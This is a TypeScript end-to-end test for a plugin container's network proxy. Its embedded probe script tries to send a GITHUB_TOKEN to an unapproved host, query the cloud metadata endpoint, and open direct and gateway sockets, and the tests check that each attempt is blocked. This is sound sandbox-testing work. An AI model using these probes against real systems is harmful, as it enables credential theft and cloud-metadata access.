import { afterAll, beforeAll, describe, expect, test } from "bun:test";
import { mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import type { NotificationMessage } from "vscode-jsonrpc/node";
import { DoupProxy, type ProxyLogEntry } from "./proxy.ts";
import { spawnPluginContainer } from "./container.ts";

// Needs docker & the proxy's image, see `task build:proxy`, & reaches out to the internet.
const enabled = process.env.DOUP_E2E === "1";
const image = "doup-e2e-probe:latest";

// A "plugin" that probes the network & reports back as a JSON-RPC notification.
const probe = `
import net from "node:net";
import os from "node:os";
const results = {};
const attempt = async (name, fn) => {
  try { results[name] = await fn(); } catch (e) { results[name] = "error: " + (e.code ?? e.message); }
};
await attempt("env", async () => process.env.GITHUB_TOKEN);
await attempt("allowed", async () => (await fetch("https://postman-echo.com/headers", {
  headers: { authorization: "Bearer " + process.env.GITHUB_TOKEN },
})).json());
await attempt("stolen", async () => (await fetch("https://example.com/", {
  headers: { authorization: "Bearer " + process.env.GITHUB_TOKEN },
})).status);
await attempt("denied", async () => (await fetch("https://www.wikipedia.org/")).status);
await attempt("metadata", async () => (await fetch("http://169.254.169.254/latest/meta-data/")).status);
await attempt("direct", () => new Promise((resolve, reject) => {
  const socket = net.connect(443, "1.1.1.1", () => { socket.destroy(); resolve("connected"); });
  socket.on("error", reject);
  socket.setTimeout(3000, () => { socket.destroy(); reject(new Error("timeout")); });
}));
await attempt("gateway", () => new Promise((resolve, reject) => {
  const ip = Object.values(os.networkInterfaces()).flat().find((i) => i.family === "IPv4" && !i.internal)?.address;
  if (!ip) return reject(new Error("no address"));
  const socket = net.connect(Number(process.env.HOST_PORT), ip.replace(/\\.\\d+$/, ".1"), () => {
    socket.destroy();
    resolve("connected");
  });
  socket.on("error", reject);
  socket.setTimeout(3000, () => { socket.destroy(); reject(new Error("timeout")); });
}));
const body = JSON.stringify({ jsonrpc: "2.0", method: "results", params: results });
process.stdout.write("Content-Length: " + Buffer.byteLength(body) + "\\r\\n\\r\\n" + body);
await new Promise((resolve) => process.stdin.on("end", resolve).resume());
`;

describe.skipIf(!enabled)("network access (e2e)", () => {
  let dir: string;
  let proxy: DoupProxy;
  // A service on the host, which a plugin must not be able to reach other than through the proxy.
  let hostService: Bun.TCPSocketListener;
  const logs: ProxyLogEntry[] = [];

  beforeAll(async () => {
    dir = mkdtempSync(`${tmpdir()}/doup-e2e-`);
    writeFileSync(`${dir}/probe.js`, probe);
    const build = Bun.spawn(["docker", "build", "-q", "-t", image, "-f", "-", dir], {
      stdin: new Blob([`FROM oven/bun:${Bun.version}-distroless\nCOPY probe.js /probe.js\nCMD ["run", "/probe.js"]\n`]),
      stdout: "ignore",
    });
    expect(await build.exited).toBe(0);
    hostService = Bun.listen({ hostname: "0.0.0.0", port: 0, socket: { data: () => {} } });
    proxy = await DoupProxy.start({ cache: false });
    proxy.onLog((entry) => logs.push(entry));
  }, 120_000);

  afterAll(async () => {
    await proxy?.dispose();
    hostService?.stop(true);
    rmSync(dir, { recursive: true, force: true });
  });

  async function run(options: Parameters<typeof spawnPluginContainer>[0]) {
    const transport = await spawnPluginContainer(options);
    try {
      return await new Promise<Record<string, unknown>>((resolve) => {
        transport.reader.listen((message) =>
          resolve((message as NotificationMessage).params as Record<string, unknown>)
        );
      });
    } finally {
      await transport.dispose!();
    }
  }

  test("a plugin has no network by default", async () => {
    const results = await run({ image, env: { HOST_PORT: String(hostService.port) } });
    for (const probe of ["allowed", "denied", "metadata", "direct", "gateway"]) {
      expect(String(results[probe])).toStartWith("error");
    }
  }, 60_000);

  test("a plugin reaches only what it's allowed to through the proxy, with secrets injected", async () => {
    const results = await run({
      image,
      env: { HOST_PORT: String(hostService.port) },
      network: { proxy, allow: ["postman-echo.com", "example.com"] },
      secrets: { GITHUB_TOKEN: { value: "real-secret-value", hosts: ["postman-echo.com"] } },
    });
    expect(results.env).toMatch(/^doup_[0-9a-f]{40}$/);
    // The echo service puts the request's headers in the body, which isn't scrubbed.
    expect((results.allowed as { headers: Record<string, string> }).headers.authorization).toBe(
      "Bearer real-secret-value",
    );
    expect(results.stolen).toBe(403);
    expect(String(results.denied)).toStartWith("error");
    expect(results.metadata).toBe(403);
    expect(String(results.direct)).toStartWith("error");
    expect(String(results.gateway)).toStartWith("error");
    expect(logs.find((l) => l.url === "https://postman-echo.com/headers")).toMatchObject({
      decision: "allowed",
      secretsUsed: ["GITHUB_TOKEN"],
    });
    expect(JSON.stringify(logs)).not.toContain("real-secret-value");
  }, 60_000);
});
